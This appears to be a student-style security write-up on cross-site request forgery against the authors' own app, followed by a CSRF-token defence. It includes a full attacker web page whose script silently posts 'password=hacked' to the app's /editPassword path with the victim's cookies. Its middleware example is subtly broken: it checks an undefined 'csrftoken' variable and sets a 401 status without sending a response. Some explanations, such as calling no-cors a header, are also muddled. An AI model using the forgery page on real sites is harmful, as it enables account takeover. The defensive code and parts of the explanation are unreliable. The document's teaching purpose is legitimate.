# Cross site request forgery

This attack is not in a category in the Owasp top 10. There are different types of attacks, but the most common is that, while the user is authenticated, the attacker sends him, via phishing for example, a link pointing to one of his servers. If the user selects that link, what his browser will do is download an HTML or Javascript file from the attacker's server, and what the code in that file will do is make a request to a sensitive path on the target server. That request will succeed because that server will think that whoever is making the request is the legitimate user, since he is authenticated, and carries the session ID given by the server.

This attack can occur in our application because we have sensitive paths, such as the "/editPassword" path. The attack has been recreated by starting a server containing the following script:

```Javascript
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta http-equiv="X-UA-Compatible" content="IE=edge">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Attacker website</title>
</head>
<body>
  <div>
    <h1>
      Attacker website
    </h1>
  </div>
  <script>
     fetch('http://localhost:5000/editPassword', {
       method: 'POST',
       credentials: 'include',
       mode: 'no-cors',
       headers: {
         'Content-Type': 'application/x-www-form-urlencoded',
         'Accept': 'application/json, text/plain, */*',
       },
       body: 'password=hacked',
     })
       .then(res => console.log(res.status))
       .catch(err => console.log(err));
  </script>
</body>
</html>
```
As we can see, this attack can be provoked because we have the NO-CORS header in our attack request, since our legitimate server has configured the CORS headers to accept as origin only those from our local server with NuxtJS, which runs on port 3000.

Protection against this type of attack is the use of CSRF tokens. These tokens work in such a way that, when a user requests an HTML form, a hidden field containing a hash associated with the user's session ID is attached to the form. That hash will be a server-generated token that is only valid for that particular user.


```Javascript
<input type="hidden" name="csrftoken" value="{{token}}">
```

That hash is only valid for a specific user because it is associated with their session ID. Using middleware, the server will check that it has that token, and if it has a token, see which user it is associated with.

```Javascript
//CSRF MIDDLEWARE
const csrf = (req, res, next) => {
    if(!csrftoken || !tokens.get(req.session.user.id).has(req.body.csrftoken)){
        res.status(401);
    } else {
        next();
    }
}
```

There are different ways to implement these CSRF tokens, one of them using the csurf module, but you can also do it manually as we have seen in the previous code.

With this, you will not be able to perform the CSRF attack because it will return an error as it does not have that token. Even if you were to make an account and try to do the attack again, that token would only work for his user.